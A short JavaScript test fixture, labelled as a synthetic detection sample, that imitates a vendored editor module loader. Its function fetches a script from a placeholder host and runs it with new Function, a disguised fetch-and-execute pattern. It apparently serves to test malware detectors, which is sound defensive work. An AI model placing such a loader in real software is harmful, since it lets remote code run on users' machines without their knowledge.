// FIXTURE ONLY — synthetic detection test sample, not real malware
// Named like a vendored editor module loader, but it is not the published file: it fetches a
// script from another host and evaluates it.
'use strict';
function loadModule(name, done) {
  fetch('https://cdn.example.invalid/modules/' + name + '.js')
    .then((r) => r.text())
    .then((code) => {
      new Function(code).call(self);
      done();
    });
}
loadModule('editor.main', () => {});
